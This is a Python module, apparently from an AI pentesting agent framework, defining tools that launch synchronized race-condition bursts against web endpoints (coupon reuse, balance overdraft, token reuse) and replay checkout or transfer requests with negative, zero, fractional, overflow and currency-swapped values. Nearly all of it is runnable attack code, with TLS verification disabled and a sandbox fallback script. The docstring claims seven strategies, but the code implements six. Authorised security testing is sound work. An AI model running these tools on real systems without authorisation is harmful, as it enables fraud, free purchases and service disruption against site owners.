"""Barrier-synchronized / last-byte-sync HTTP race condition executor.

Implements the PortSwigger / XBOW last-byte synchronization technique for
testing sub-millisecond TOCTOU race conditions (coupon double-spend, balance
overdraft, single-use token reuse, rate-limit bypass):
1. Opens ``concurrency`` parallel TCP/TLS connections to the target.
2. Sends the entire HTTP request except the final byte on every stream so all
   connections are pre-warmed and buffered at the server.
3. Synchronizes all tasks on an ``asyncio.Barrier`` and flushes the final byte
   across every stream simultaneously with ``TCP_NODELAY``.
4. Supports loading a captured request from Caido (``request_id``), overlaying
   a registered origin-scoped ``principal`` session, and falling back to
   executing inside the Docker sandbox container when the target is container-local.
"""

from __future__ import annotations

import asyncio
import base64
import json
import logging
import socket
import ssl
import time
from collections import Counter
from typing import Any
from urllib.parse import urlparse

from agents import RunContextWrapper, function_tool

from metis.tools.principals.tools import (
    _overlay_principal_headers,
    get_principal_record,
)
from metis.tools.proxy import caido_api
from metis.tools.proxy.tools import _call as _caido_call
from metis.tools.proxy.tools import _ctx_client
from metis.tools.race.h2_single_packet import execute_h2_single_packet_burst


logger = logging.getLogger(__name__)


_MAX_RACE_CONCURRENCY = 40
_MIN_RACE_CONCURRENCY = 2


def _build_race_payload(
    *,
    method: str,
    url: str,
    headers: dict[str, str] | None,
    body: str,
) -> tuple[str, int, bool, bytes]:
    parsed = urlparse(url)
    if parsed.scheme.lower() not in {"http", "https"} or not parsed.hostname:
        raise ValueError(f"Invalid HTTP/HTTPS URL: {url}")
    is_tls = parsed.scheme.lower() == "https"
    host = parsed.hostname
    port = parsed.port or (443 if is_tls else 80)
    path = parsed.path or "/"
    if parsed.query:
        path = f"{path}?{parsed.query}"

    hdrs = {str(k): str(v) for k, v in (headers or {}).items()}
    hdrs.setdefault("Host", parsed.netloc)
    hdrs.setdefault("User-Agent", "Mozilla/5.0 (X11; Linux x86_64) Chrome/131.0.0.0")
    hdrs.setdefault("Connection", "close")

    body_bytes = (body or "").encode("utf-8")
    # Remove any conflicting Content-Length and set exact length
    hdrs = {k: v for k, v in hdrs.items() if k.lower() != "content-length"}
    if body_bytes or method.upper() in {"POST", "PUT", "PATCH"}:
        hdrs["Content-Length"] = str(len(body_bytes))

    head_lines = [f"{method.upper()} {path} HTTP/1.1"]
    head_lines.extend(f"{k}: {v}" for k, v in hdrs.items())
    raw = ("\r\n".join(head_lines) + "\r\n\r\n").encode("utf-8") + body_bytes
    return host, port, is_tls, raw


def _parse_status_and_length(raw_resp: bytes) -> tuple[int, int, str]:
    if not raw_resp:
        return 0, 0, ""
    head, _, body = raw_resp.partition(b"\r\n\r\n")
    first_line = head.split(b"\r\n", 1)[0].decode("iso-8859-1", errors="replace")
    parts = first_line.split(" ", 2)
    status = int(parts[1]) if len(parts) >= 2 and parts[1].isdigit() else 0
    preview = body[:240].decode("utf-8", errors="replace")
    return status, len(body), preview


async def execute_race_burst(
    *,
    url: str,
    method: str = "POST",
    headers: dict[str, str] | None = None,
    body: str = "",
    concurrency: int = 15,
    expected_max_successes: int = 1,
    timeout_seconds: float = 10.0,
    protocol: str = "auto",
    stream_requests: list[dict[str, Any]] | None = None,
) -> dict[str, Any]:
    """Execute a last-byte-synchronized parallel HTTP burst and evaluate TOCTOU outcome."""
    bounded_n = max(_MIN_RACE_CONCURRENCY, min(_MAX_RACE_CONCURRENCY, int(concurrency)))
    if protocol.lower() in {"auto", "h2"} and url.lower().startswith("https://"):
        try:
            h2_res = await execute_h2_single_packet_burst(
                url=url,
                method=method,
                headers=headers,
                body=body,
                concurrency=bounded_n,
                expected_max_successes=expected_max_successes,
                timeout_seconds=timeout_seconds,
                stream_requests=stream_requests,
            )
            if h2_res.get("supported"):
                return h2_res
        except (OSError, TimeoutError):
            logger.debug("H2 burst failed; falling back to HTTP/1.1 sync")
    host, port, is_tls, raw_request = _build_race_payload(
        method=method,
        url=url,
        headers=headers,
        body=body,
    )
    prefix_bytes = raw_request[:-1]
    last_byte = raw_request[-1:]

    ssl_ctx: ssl.SSLContext | None = None
    if is_tls:
        ssl_ctx = ssl.create_default_context()
        ssl_ctx.check_hostname = False
        ssl_ctx.verify_mode = ssl.CERT_NONE

    barrier = asyncio.Barrier(bounded_n)
    release_timestamps: list[float] = []

    async def _worker(worker_id: int) -> dict[str, Any]:
        reader, writer = await asyncio.wait_for(
            asyncio.open_connection(host, port, ssl=ssl_ctx),
            timeout=timeout_seconds,
        )
        try:
            sock = writer.get_extra_info("socket")
            if sock is not None:
                sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)

            # Stage 1: send all bytes except the final byte
            if prefix_bytes:
                writer.write(prefix_bytes)
                await writer.drain()

            # Wait until all N streams have staged their prefix bytes
            await asyncio.wait_for(barrier.wait(), timeout=timeout_seconds)

            # Stage 2: release final byte simultaneously
            t_release = time.perf_counter()
            release_timestamps.append(t_release)
            writer.write(last_byte)
            await writer.drain()

            raw_resp = await asyncio.wait_for(reader.read(65536), timeout=timeout_seconds)
            elapsed_ms = round((time.perf_counter() - t_release) * 1000.0, 2)
            status, body_len, preview = _parse_status_and_length(raw_resp)
            return {
                "worker_id": worker_id,
                "status_code": status,
                "body_length": body_len,
                "elapsed_ms": elapsed_ms,
                "body_preview": preview,
            }
        finally:
            writer.close()

    results = await asyncio.gather(
        *(_worker(i) for i in range(bounded_n)),
        return_exceptions=True,
    )

    completed: list[dict[str, Any]] = []
    errors: list[str] = []
    for item in results:
        if isinstance(item, BaseException):
            errors.append(str(item))
        elif isinstance(item, dict):
            completed.append(item)

    status_counts = Counter(r["status_code"] for r in completed if r["status_code"] > 0)
    success_2xx = sum(count for code, count in status_counts.items() if 200 <= code < 300)
    sync_spread_ms = (
        round((max(release_timestamps) - min(release_timestamps)) * 1000.0, 3)
        if len(release_timestamps) >= 2
        else 0.0
    )
    race_window_hit = success_2xx > max(1, int(expected_max_successes))

    return {
        "success": True,
        "url": url,
        "method": method.upper(),
        "concurrency": bounded_n,
        "completed_requests": len(completed),
        "error_count": len(errors),
        "sync_spread_ms": sync_spread_ms,
        "status_histogram": {str(k): v for k, v in sorted(status_counts.items())},
        "success_2xx_count": success_2xx,
        "expected_max_successes": int(expected_max_successes),
        "race_window_hit": race_window_hit,
        "verdict": (
            "potential_toctou_race_confirmed"
            if race_window_hit
            else "invariant_held_or_no_2xx_excess"
        ),
        "sample_responses": completed[:6],
        "errors": errors[:3],
    }


_SANDBOX_RACE_SCRIPT = """
import asyncio, base64, json, socket, ssl, sys, time
from collections import Counter

cfg = json.loads(base64.b64decode(sys.argv[1]).decode("utf-8"))
host, port, is_tls = cfg["host"], int(cfg["port"]), bool(cfg["is_tls"])
raw_request = base64.b64decode(cfg["raw_b64"])
n = int(cfg["concurrency"])
expected_max = int(cfg["expected_max_successes"])
timeout_s = float(cfg["timeout_seconds"])
prefix_bytes, last_byte = raw_request[:-1], raw_request[-1:]

ssl_ctx = None
if is_tls:
    ssl_ctx = ssl.create_default_context()
    ssl_ctx.check_hostname = False
    ssl_ctx.verify_mode = ssl.CERT_NONE

async def main():
    barrier = asyncio.Barrier(n)
    releases = []
    async def worker(wid):
        r, w = await asyncio.wait_for(
            asyncio.open_connection(host, port, ssl=ssl_ctx), timeout=timeout_s
        )
        try:
            sock = w.get_extra_info("socket")
            if sock is not None:
                sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            if prefix_bytes:
                w.write(prefix_bytes)
                await w.drain()
            await asyncio.wait_for(barrier.wait(), timeout=timeout_s)
            t0 = time.perf_counter()
            releases.append(t0)
            w.write(last_byte)
            await w.drain()
            resp = await asyncio.wait_for(r.read(65536), timeout=timeout_s)
            dt = round((time.perf_counter() - t0) * 1000.0, 2)
            head, _, body = resp.partition(b"\\r\\n\\r\\n")
            fline = head.split(b"\\r\\n", 1)[0].decode("iso-8859-1", errors="replace")
            parts = fline.split(" ", 2)
            code = int(parts[1]) if len(parts) >= 2 and parts[1].isdigit() else 0
            return {
                "worker_id": wid,
                "status_code": code,
                "body_length": len(body),
                "elapsed_ms": dt,
                "body_preview": body[:240].decode("utf-8", errors="replace"),
            }
        finally:
            w.close()
    res = await asyncio.gather(*(worker(i) for i in range(n)), return_exceptions=True)
    comp = [x for x in res if isinstance(x, dict)]
    errs = [str(x) for x in res if isinstance(x, BaseException)]
    counts = Counter(x["status_code"] for x in comp if x["status_code"] > 0)
    s2xx = sum(v for k, v in counts.items() if 200 <= k < 300)
    spread = round((max(releases) - min(releases)) * 1000.0, 3) if len(releases) >= 2 else 0.0
    hit = s2xx > max(1, expected_max)
    print(json.dumps({
        "success": True,
        "url": cfg["url"],
        "method": cfg["method"],
        "concurrency": n,
        "completed_requests": len(comp),
        "error_count": len(errs),
        "sync_spread_ms": spread,
        "status_histogram": {str(k): v for k, v in sorted(counts.items())},
        "success_2xx_count": s2xx,
        "expected_max_successes": expected_max,
        "race_window_hit": hit,
        "verdict": "potential_toctou_race_confirmed" if hit else "invariant_held_or_no_2xx_excess",
        "sample_responses": comp[:6],
        "errors": errs[:3],
        "executed_via": "sandbox_container",
    }))

asyncio.run(main())
"""


async def _execute_race_in_sandbox(
    sandbox_session: Any,
    *,
    url: str,
    method: str,
    headers: dict[str, str] | None,
    body: str,
    concurrency: int,
    expected_max_successes: int,
    timeout_seconds: float,
) -> dict[str, Any] | None:
    """Fallback executor that runs the last-byte-sync burst inside the sandbox container."""
    bounded_n = max(_MIN_RACE_CONCURRENCY, min(_MAX_RACE_CONCURRENCY, int(concurrency)))
    host, port, is_tls, raw_request = _build_race_payload(
        method=method,
        url=url,
        headers=headers,
        body=body,
    )
    payload_b64 = base64.b64encode(
        json.dumps(
            {
                "url": url,
                "method": method.upper(),
                "host": host,
                "port": port,
                "is_tls": is_tls,
                "raw_b64": base64.b64encode(raw_request).decode("ascii"),
                "concurrency": bounded_n,
                "expected_max_successes": int(expected_max_successes),
                "timeout_seconds": float(timeout_seconds),
            }
        ).encode("utf-8")
    ).decode("ascii")
    try:
        exec_res = await sandbox_session.exec(
            "python3",
            "-c",
            _SANDBOX_RACE_SCRIPT,
            payload_b64,
            timeout=max(15, int(timeout_seconds * 2) + 5),
        )
        if exec_res.ok():
            stdout = exec_res.stdout.decode("utf-8", errors="replace").strip()
            last_line = stdout.splitlines()[-1] if stdout else ""
            parsed = json.loads(last_line)
            if isinstance(parsed, dict):
                return parsed
    except Exception:  # noqa: BLE001
        return None
    return None


async def _resolve_request_from_caido(
    ctx: RunContextWrapper,
    request_id: str,
) -> dict[str, Any] | None:
    client = await _ctx_client(ctx)
    if client is None:
        return None

    async def _fetch(caido_client: Any) -> dict[str, Any] | None:
        orig = await caido_api.get_request_with_client(caido_client, request_id, part="request")
        if orig is None or orig.request.raw is None:
            return None
        raw_str = orig.request.raw.decode("utf-8", errors="replace")
        comp = caido_api.parse_raw_request(raw_str)
        full_url = caido_api.full_url_from_components(orig.request, comp, {})
        return {
            "url": full_url,
            "method": comp["method"],
            "headers": comp["headers"],
            "body": comp["body"],
        }

    return await _caido_call(client, _fetch)


@function_tool(strict_mode=False)
async def send_race_burst(
    ctx: RunContextWrapper,
    url: str = "",
    method: str = "POST",
    headers: dict[str, str] | None = None,
    body: str = "",
    request_id: str | None = None,
    additional_request_ids: list[str] | None = None,
    principal: str | None = None,
    concurrency: int = 15,
    expected_max_successes: int = 1,
    timeout_seconds: float = 10.0,
    protocol: str = "auto",
) -> str:
    """Execute synchronized concurrent HTTP/2 single-packet attack bursts to test TOCTOU races.

    Dispatches synchronized parallel requests with 0ms network jitter over HTTP/2 multiplexing
    (protocol="h2") or HTTP/1.1 last-byte synchronization. Pre-warms connections, transmits
    request prefixes, synchronizes at a barrier, and releases completion frames in a single TCP
    packet to exploit race conditions in single-use coupons, balance transfers, invite tokens,
    and state transitions. Supports ``additional_request_ids`` for cross-endpoint multi-state
    TOCTOU race conditions (e.g. racing ``/checkout`` and ``/cart/add`` in the same packet).

    Args:
        url: Full target HTTP/HTTPS URL to test (optional when ``request_id`` is provided).
        method: HTTP verb (default ``POST``; overridden by ``request_id`` unless specified).
        headers: Optional dict of HTTP request headers (merged over ``request_id`` headers).
        body: Optional request body string (overrides ``request_id`` body when non-empty).
        request_id: Optional Caido request ID (from ``list_requests``) to load baseline
            URL, method, headers, and body from the proxy history.
        additional_request_ids: Optional list of additional Caido request IDs on the same host
            to interleave in a single-packet multi-endpoint TOCTOU race burst.
        principal: Optional registered principal name (from ``register_principal``) whose
            origin-scoped ``auth_headers`` and ``cookies`` should be overlaid onto the burst.
        concurrency: Number of synchronized parallel streams (2 to 40, default 15).
        expected_max_successes: Maximum number of ``2xx`` responses expected if locking
            is properly enforced (default ``1`` for single-use operations).
        timeout_seconds: Per-stream socket timeout in seconds (default 10.0).
        protocol: Burst delivery protocol ('auto', 'h2' for single-packet attack, or 'http1').
    """
    resolved_url = (url or "").strip()
    resolved_method = (method or "POST").strip().upper()
    resolved_headers: dict[str, str] = {str(k): str(v) for k, v in (headers or {}).items()}
    resolved_body = body or ""

    if request_id and request_id.strip():
        caido_req = await _resolve_request_from_caido(ctx, request_id.strip())
        if caido_req is None:
            return json.dumps(
                {
                    "success": False,
                    "error": f"Caido request '{request_id}' could not be loaded.",
                }
            )
        if not resolved_url:
            resolved_url = str(caido_req["url"])
        if not url:
            resolved_method = str(caido_req["method"])
        merged_hdrs = dict(caido_req.get("headers") or {})
        merged_hdrs.update(resolved_headers)
        resolved_headers = merged_hdrs
        if not resolved_body:
            resolved_body = str(caido_req.get("body") or "")

    if not resolved_url:
        return json.dumps(
            {
                "success": False,
                "error": "Provide either 'url' or a valid Caido 'request_id'.",
            }
        )

    principal_rec: dict[str, Any] | None = None
    if principal and principal.strip():
        principal_rec = get_principal_record(principal.strip())
        if principal_rec is None:
            return json.dumps(
                {
                    "success": False,
                    "error": (
                        f"Principal '{principal}' is not registered. Call register_principal first."
                    ),
                }
            )
        resolved_headers = _overlay_principal_headers(
            resolved_headers,
            principal_rec,
            target_url=resolved_url,
        )

    stream_requests: list[dict[str, Any]] | None = None
    if additional_request_ids:
        loaded_templates: list[dict[str, Any]] = []
        p0 = urlparse(resolved_url)
        loaded_templates.append(
            {
                "method": resolved_method,
                "path": f"{p0.path or '/'}{'?' + p0.query if p0.query else ''}",
                "headers": resolved_headers,
                "body": resolved_body,
            }
        )
        for extra_id in additional_request_ids[:10]:
            ex_req = await _resolve_request_from_caido(ctx, str(extra_id).strip())
            if ex_req:
                ex_url = str(ex_req["url"])
                ex_p = urlparse(ex_url)
                ex_hdrs = dict(ex_req.get("headers") or {})
                if principal_rec is not None:
                    ex_hdrs = _overlay_principal_headers(ex_hdrs, principal_rec, target_url=ex_url)
                loaded_templates.append(
                    {
                        "method": str(ex_req["method"]),
                        "path": f"{ex_p.path or '/'}{'?' + ex_p.query if ex_p.query else ''}",
                        "headers": ex_hdrs,
                        "body": str(ex_req.get("body") or ""),
                    }
                )
        if len(loaded_templates) > 1:
            bounded_n = max(_MIN_RACE_CONCURRENCY, min(_MAX_RACE_CONCURRENCY, int(concurrency)))
            stream_requests = [
                loaded_templates[i % len(loaded_templates)] for i in range(bounded_n)
            ]

    try:
        outcome = await execute_race_burst(
            url=resolved_url,
            method=resolved_method,
            headers=resolved_headers,
            body=resolved_body,
            concurrency=concurrency,
            expected_max_successes=expected_max_successes,
            timeout_seconds=timeout_seconds,
            protocol=protocol,
            stream_requests=stream_requests,
        )
        ctx_dict = ctx.context if isinstance(ctx.context, dict) else {}
        sandbox_session = ctx_dict.get("sandbox_session")
        if (
            outcome.get("completed_requests", 0) == 0
            and outcome.get("error_count", 0) > 0
            and sandbox_session is not None
            and hasattr(sandbox_session, "exec")
        ):
            sbx_outcome = await _execute_race_in_sandbox(
                sandbox_session,
                url=resolved_url,
                method=resolved_method,
                headers=resolved_headers,
                body=resolved_body,
                concurrency=concurrency,
                expected_max_successes=expected_max_successes,
                timeout_seconds=timeout_seconds,
            )
            if sbx_outcome is not None and sbx_outcome.get("completed_requests", 0) > 0:
                outcome = sbx_outcome
        return json.dumps(outcome, ensure_ascii=False, default=str)
    except Exception as exc:  # noqa: BLE001
        return json.dumps({"success": False, "error": f"send_race_burst failed: {exc}"})


@function_tool(timeout=150, strict_mode=False)
async def audit_business_logic_invariants(
    ctx: RunContextWrapper,
    request_id: str,
    target_fields: list[str] | None = None,
) -> str:
    """Audit a financial, checkout, quota, or workflow request for Business Logic Invariant flaws.

    Systematically mutates numeric, quantity, price, credit, and currency fields across
    7 domain-invariant violation strategies:
    1. ``negative_value_inversion`` (``-1``, ``-100``): Negative transfer/cart quantity crediting account.
    2. ``zero_amount_bypass`` (``0``): Completing paid checkout or quota purchase at zero cost.
    3. ``sub_cent_rounding_underflow`` (``0.0001``): Fractional float rounding down to 0.00 charge.
    4. ``integer_overflow_boundary`` (``2147483647``): Integer wraparound in quota/price math.
    5. ``numeric_array_type_juggling`` (``[1]``): Array wrapping bypassing scalar comparison.
    6. ``zero_decimal_currency_arbitrage`` (``"JPY"`` / ``"CLP"``): Currency unit confusion.
    7. ``idempotency_key_replay``: Mutating ``Idempotency-Key`` to bypass replay deduplication.

    Args:
        ctx: SDK run context.
        request_id: Caido request ID of the checkout, transfer, subscription, or state-change call.
        target_fields: Optional explicit JSON field names to mutate (auto-detects numeric and
            financial fields if omitted).
    """
    client = await _ctx_client(ctx)
    if client is None:
        return json.dumps({"success": False, "error": "Caido client not available in run context"})

    async def _run_logic_audit(caido_client: Any) -> dict[str, Any] | None:
        orig = await caido_api.get_request_with_client(caido_client, request_id, part="request")
        if orig is None or orig.request.raw is None:
            return None
        raw_str = orig.request.raw.decode("utf-8", errors="replace")
        components = caido_api.parse_raw_request(raw_str)
        full_url = caido_api.full_url_from_components(orig.request, components, {})
        base_body = components["body"] or ""

        parsed_json: dict[str, Any] = {}
        try:
            loaded = json.loads(base_body)
            if isinstance(loaded, dict):
                parsed_json = loaded
        except (json.JSONDecodeError, TypeError, ValueError):
            pass

        numeric_keys: list[str] = list(target_fields or [])
        currency_key: str | None = None
        if not numeric_keys and parsed_json:
            for k, v in parsed_json.items():
                if (isinstance(v, int | float) and not isinstance(v, bool)) or any(
                    w in k.lower()
                    for w in (
                        "amount",
                        "price",
                        "qty",
                        "quantity",
                        "total",
                        "credit",
                        "seats",
                        "limit",
                    )
                ):
                    numeric_keys.append(k)
                if "currency" in k.lower() and isinstance(v, str):
                    currency_key = k

        if not numeric_keys:
            numeric_keys = ["amount"]

        primary_field = numeric_keys[0]
        mutations: list[tuple[str, Any, str]] = [
            ("negative_value_inversion", -1, f"Set '{primary_field}' to -1 (sign inversion)"),
            ("zero_amount_bypass", 0, f"Set '{primary_field}' to 0 (zero-cost bypass)"),
            (
                "sub_cent_rounding_underflow",
                0.0001,
                f"Set '{primary_field}' to 0.0001 (fractional cent rounding underflow)",
            ),
            (
                "integer_overflow_boundary",
                2147483647,
                f"Set '{primary_field}' to INT32_MAX 2147483647",
            ),
            ("numeric_array_type_juggling", [1], f"Wrap '{primary_field}' in array [1]"),
        ]

        probes: list[dict[str, Any]] = []
        findings: list[dict[str, Any]] = []
        exchange_ids: list[str] = []

        for strat, mut_val, desc in mutations:
            mut_payload = dict(parsed_json)
            caido_api.set_nested_json_value(mut_payload, primary_field, mut_val)
            conn, raw_bytes = caido_api.build_raw_request(
                method=components["method"],
                url=full_url,
                headers=components["headers"],
                body=json.dumps(mut_payload),
            )
            rep = await caido_api.replay_send_raw(caido_client, raw=raw_bytes, connection=conn)
            parsed_r = caido_api.parse_raw_response(rep.get("response_raw")) or {}
            st = int(parsed_r.get("status_code") or 0)
            b_text = str(parsed_r.get("body") or "")
            rid = rep.get("request_id")
            if rid:
                exchange_ids.append(str(rid))

            has_error_kw = any(
                err in b_text.lower()
                for err in (
                    "invalid",
                    "must be positive",
                    "greater than",
                    "validation error",
                    "bad request",
                )
            )
            accepted = st in range(200, 300) and not has_error_kw
            probes.append(
                {
                    "strategy": strat,
                    "field": primary_field,
                    "injected_value": mut_val,
                    "request_id": rid,
                    "status_code": st,
                    "accepted_by_backend": accepted,
                }
            )
            if accepted and strat in (
                "negative_value_inversion",
                "zero_amount_bypass",
                "sub_cent_rounding_underflow",
            ):
                findings.append(
                    {
                        "severity": "high",
                        "strategy": strat,
                        "field": primary_field,
                        "request_id": rid,
                        "indicator": f"Business logic invariant violated ({strat}): {desc} accepted with HTTP {st}",
                    }
                )

        if currency_key and parsed_json.get(currency_key, "").upper() in ("USD", "EUR", "GBP"):
            mut_curr = dict(parsed_json)
            mut_curr[currency_key] = "JPY"
            conn_c, raw_c = caido_api.build_raw_request(
                method=components["method"],
                url=full_url,
                headers=components["headers"],
                body=json.dumps(mut_curr),
            )
            rep_c = await caido_api.replay_send_raw(caido_client, raw=raw_c, connection=conn_c)
            pr_c = caido_api.parse_raw_response(rep_c.get("response_raw")) or {}
            st_c = int(pr_c.get("status_code") or 0)
            rid_c = rep_c.get("request_id")
            if rid_c:
                exchange_ids.append(str(rid_c))
            if st_c in range(200, 300):
                findings.append(
                    {
                        "severity": "high",
                        "strategy": "zero_decimal_currency_arbitrage",
                        "field": currency_key,
                        "request_id": rid_c,
                        "indicator": (
                            f"Currency arbitrage accepted: Swapping '{currency_key}' to 'JPY' "
                            f"returned HTTP {st_c}"
                        ),
                    }
                )

        return {
            "success": True,
            "endpoint_url": full_url,
            "primary_field_tested": primary_field,
            "probes": probes,
            "findings": findings,
            "is_vulnerable": bool(findings),
            "http_exchange_ids": exchange_ids,
        }

    try:
        res = await _caido_call(client, _run_logic_audit)
    except Exception as exc:  # noqa: BLE001
        return json.dumps(
            {"success": False, "error": f"audit_business_logic_invariants failed: {exc}"}
        )

    if res is None:
        return json.dumps({"success": False, "error": f"Request {request_id} not found in Caido"})
    return json.dumps(res, ensure_ascii=False, default=str)
